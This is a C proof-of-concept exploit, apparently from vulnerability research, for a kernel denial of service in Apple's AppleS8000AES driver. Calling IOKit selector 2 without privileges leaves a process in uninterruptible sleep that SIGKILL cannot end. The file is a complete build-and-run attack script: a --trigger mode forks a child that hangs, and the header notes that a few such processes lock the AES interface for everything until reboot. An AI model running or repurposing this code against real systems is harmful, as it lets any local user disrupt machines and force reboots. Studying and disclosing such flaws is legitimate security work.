/*
 * aes_hang_poc.c — Minimal PoC for IOAESAccelerator Uninterruptible Hang (V-003)
 *
 * VULNERABILITY: AppleS8000AES kext (com.apple.driver.AppleS8000AES) allows any
 * unprivileged process to call IOConnectCallScalarMethod with selector 2 on the
 * IOAESAcceleratorUserClient. This dispatches a hardware AES command that waits
 * for completion in an uninterruptible kernel code path. Without valid parameters
 * (key material, IV, data buffer), the AES hardware never signals completion,
 * leaving the calling thread permanently stuck in kernel space.
 *
 * The resulting process:
 *   - Enters 'U' (uninterruptible sleep) state
 *   - Cannot be killed with SIGKILL (signal delivery requires interruptible state)
 *   - Persists as an unkillable zombie until reboot
 *   - Holds kernel resources (Mach port, IOConnect, IOKit objects) indefinitely
 *
 * IMPACT:
 *   - Denial of service: any unprivileged user (UID 501, no entitlements) can
 *     create permanent unkillable processes
 *   - After ~2 hung processes, the IOKit AES interface locks up for ALL processes
 *   - Recovery requires full system reboot
 *   - Does NOT affect CommonCrypto/CryptoKit (they use corecrypto kext directly)
 *   - Does NOT cause kernel panic or memory corruption
 *
 * AFFECTED:
 *   - Confirmed: A18 Pro (MacBook Neo, T8140), M5 (MacBook Air, T8142)
 *   - Likely: ALL Apple Silicon (same kext loaded on all: com.apple.driver.AppleS8000AES)
 *   - iOS: same kext present, but app sandbox may restrict IOServiceOpen
 *
 * BUILD:
 *   clang -o aes_hang_poc aes_hang_poc.c -framework IOKit -framework CoreFoundation
 *
 * USAGE:
 *   ./aes_hang_poc --check      # Safe: verify service is accessible, do NOT trigger hang
 *   ./aes_hang_poc --trigger     # DANGEROUS: will create an unkillable process (reboot needed)
 *
 * WARNING: Running with --trigger WILL create an unkillable zombie process.
 *          The only recovery is a full system reboot.
 *          DO NOT run --trigger unless you are prepared to reboot.
 *
 * Discovery: Phase 20.2, 2026-03-13
 * Catalog: V-003
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <sys/wait.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>

#define SERVICE_NAME "AppleS8000AESAccelerator"
#define HANG_SELECTOR 2
#define IOKIT_TYPE 0

/*
 * alarm_fired — set by SIGALRM in the parent process to detect child hang.
 * The child process itself will NOT receive the alarm because it is stuck
 * in uninterruptible kernel sleep (signals cannot be delivered).
 */
static volatile sig_atomic_t alarm_fired = 0;
static void alarm_handler(int sig) { (void)sig; alarm_fired = 1; }

/*
 * Open the AppleS8000AESAccelerator service and return an IOKit connection.
 * Returns KERN_SUCCESS on success, error code otherwise.
 * No entitlements or elevated privileges required.
 */
static kern_return_t open_aes_service(io_connect_t *conn_out) {
    CFMutableDictionaryRef match = IOServiceMatching(SERVICE_NAME);
    if (!match) return KERN_FAILURE;

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, match);
    /* match is consumed by IOServiceGetMatchingService */
    if (svc == IO_OBJECT_NULL) return KERN_FAILURE;

    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), IOKIT_TYPE, conn_out);
    IOObjectRelease(svc);
    return kr;
}

/*
 * check_mode — Verify that the service is accessible and selector 2 behavior
 * can be characterized without triggering the hang. This is safe to run.
 *
 * Selector map (from Phase 20.2):
 *   sel 0:   0xe00002c2 (Error) — init-related, fails without setup
 *   sel 1:   0xe00002c2 (Error) — init-related, fails without setup
 *   sel 2:   HANGS (uninterruptible) — hardware AES dispatch, never returns
 *   sel 3+:  0xe0000001 (NotPrivileged) — privilege-gated
 */
static int check_mode(void) {
    printf("=== V-003 IOAESAccelerator Hang — CHECK MODE (safe) ===\n\n");

    io_connect_t conn;
    kern_return_t kr = open_aes_service(&conn);

    if (kr != KERN_SUCCESS) {
        printf("[FAIL] Cannot open %s: 0x%08x\n", SERVICE_NAME, kr);
        printf("  This may indicate the kext is not loaded or service is unavailable.\n");
        return 1;
    }
    printf("[OK] Service opened: %s (connection: 0x%x)\n", SERVICE_NAME, conn);
    printf("  No entitlements required. Unprivileged access confirmed.\n\n");

    /* Probe non-hanging selectors to confirm expected behavior */
    printf("Selector map (safe selectors only):\n");
    const char *expected[] = {"Error (init)", "Error (init)", NULL,
                              "NotPrivileged", "NotPrivileged"};
    for (int sel = 0; sel <= 4; sel++) {
        if (sel == HANG_SELECTOR) {
            printf("  sel %d: *** SKIP — this is the hang selector ***\n", sel);
            continue;
        }
        kr = IOConnectCallScalarMethod(conn, sel, NULL, 0, NULL, NULL);
        printf("  sel %d: 0x%08x (%s)\n", sel, kr, expected[sel] ? expected[sel] : "?");
    }

    printf("\n[RESULT] Service is accessible from unprivileged context.\n");
    printf("  Selector 2 (the hang trigger) was NOT called.\n");
    printf("  To reproduce the hang, run with --trigger (requires reboot after).\n");

    IOServiceClose(conn);
    return 0;
}

/*
 * trigger_mode — Actually reproduce the hang. Uses fork() to isolate the
 * hanging call in a child process so the parent can observe and report.
 *
 * The child will:
 *   1. Open its own connection to AppleS8000AESAccelerator
 *   2. Call IOConnectCallScalarMethod(conn, 2, NULL, 0, NULL, NULL)
 *   3. Enter uninterruptible kernel sleep (never return)
 *
 * The parent will:
 *   1. Wait 10 seconds for the child
 *   2. Attempt SIGKILL
 *   3. Confirm the child is unkillable
 *   4. Report findings
 *
 * WARNING: After this function, the child PID will be an unkillable zombie.
 *          A reboot is required to clean it up.
 */
static int trigger_mode(void) {
    printf("=== V-003 IOAESAccelerator Hang — TRIGGER MODE ===\n\n");
    printf("WARNING: This WILL create an unkillable zombie process.\n");
    printf("         Reboot required to recover.\n\n");

    /* Verify service is accessible first */
    io_connect_t test_conn;
    kern_return_t kr = open_aes_service(&test_conn);
    if (kr != KERN_SUCCESS) {
        printf("[FAIL] Cannot open %s: 0x%08x\n", SERVICE_NAME, kr);
        return 1;
    }
    IOServiceClose(test_conn);
    printf("[OK] Service accessible. Forking child to trigger hang...\n\n");

    pid_t child = fork();
    if (child < 0) {
        perror("fork");
        return 1;
    }

    if (child == 0) {
        /*
         * CHILD PROCESS
         *
         * Open a fresh connection (not inherited) and call selector 2.
         * This call will enter an uninterruptible kernel wait and never return.
         * The alarm() below is set as documentation — it will NOT fire because
         * the process will be in 'U' state where signals cannot be delivered.
         */
        alarm(30); /* Will not fire — process is in uninterruptible sleep */

        io_connect_t conn;
        kern_return_t ckr = open_aes_service(&conn);
        if (ckr != KERN_SUCCESS) _exit(2);

        /* >>> THIS IS THE HANG TRIGGER <<< */
        /* IOConnectCallScalarMethod dispatches to the AES hardware command queue.
         * With NULL inputs and selector 2, the kernel enters a synchronous wait
         * for AES hardware completion that never arrives. The wait is in an
         * uninterruptible code path — no signals, no timeout, no recovery. */
        ckr = IOConnectCallScalarMethod(conn, HANG_SELECTOR, NULL, 0, NULL, NULL);

        /* If we somehow reach here, the hang did not occur */
        printf("CHILD: selector 2 returned 0x%08x (unexpected!)\n", ckr);
        IOServiceClose(conn);
        _exit(0);
    }

    /* PARENT PROCESS — observe the child */
    printf("Child PID: %d\n", child);
    printf("Waiting 10 seconds for child to complete (it should not)...\n");

    int status;
    for (int i = 0; i < 10; i++) {
        sleep(1);
        pid_t w = waitpid(child, &status, WNOHANG);
        if (w > 0) {
            printf("Child exited after %d seconds (status=%d) — hang NOT reproduced.\n",
                   i + 1, WIFEXITED(status) ? WEXITSTATUS(status) : -1);
            return 0;
        }
    }

    printf("Child is HUNG after 10 seconds. Attempting SIGKILL...\n");
    kill(child, SIGKILL);
    sleep(2);

    pid_t w = waitpid(child, &status, WNOHANG);
    if (w == 0) {
        printf("\n=== CONFIRMED: V-003 IOAESAccelerator Uninterruptible Hang ===\n");
        printf("  PID %d is stuck in uninterruptible kernel state ('U')\n", child);
        printf("  SIGKILL had no effect — process is unkillable\n");
        printf("  Verify with: ps aux | grep %d\n", child);
        printf("  Process state will show 'U' (uninterruptible sleep)\n");
        printf("  Recovery: reboot required\n");
        return 0;
    } else {
        printf("Child was killed by SIGKILL — hang was interruptible (unexpected).\n");
        return 0;
    }
}

static void usage(const char *prog) {
    printf("Usage: %s [--check | --trigger]\n\n", prog);
    printf("  --check    Safe mode: verify service access without triggering hang\n");
    printf("  --trigger  DANGEROUS: reproduce the hang (creates unkillable zombie)\n");
    printf("\n");
    printf("V-003: IOAESAccelerator Uninterruptible Kernel Hang\n");
    printf("  AppleS8000AES kext, selector 2, unprivileged kernel DoS\n");
}

int main(int argc, char **argv) {
    if (argc < 2) {
        usage(argv[0]);
        return 1;
    }

    if (strcmp(argv[1], "--check") == 0) {
        return check_mode();
    } else if (strcmp(argv[1], "--trigger") == 0) {
        return trigger_mode();
    } else {
        usage(argv[0]);
        return 1;
    }
}
